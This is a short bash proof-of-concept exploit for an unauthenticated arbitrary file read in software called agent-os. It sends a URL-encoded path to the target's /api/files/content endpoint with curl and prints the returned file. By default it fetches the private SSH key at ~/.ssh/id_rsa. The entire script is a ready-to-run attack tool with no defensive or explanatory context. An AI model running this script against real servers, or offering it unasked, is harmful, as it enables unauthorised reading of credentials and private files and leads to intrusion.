#!/usr/bin/env bash
# agent-os — Unauthenticated Arbitrary File Read
# Usage: bash file_read.sh <target_url> <path>
TARGET="${1:?Usage: $0 <target_url> <path>}"
PATH_ARG="${2:-~/.ssh/id_rsa}"
echo "[*] Reading: $PATH_ARG"
curl -s "$TARGET/api/files/content?path=$(python3 -c "import urllib.parse,sys; print(urllib.parse.quote(sys.argv[1]))" "$PATH_ARG")" | python3 -m json.tool
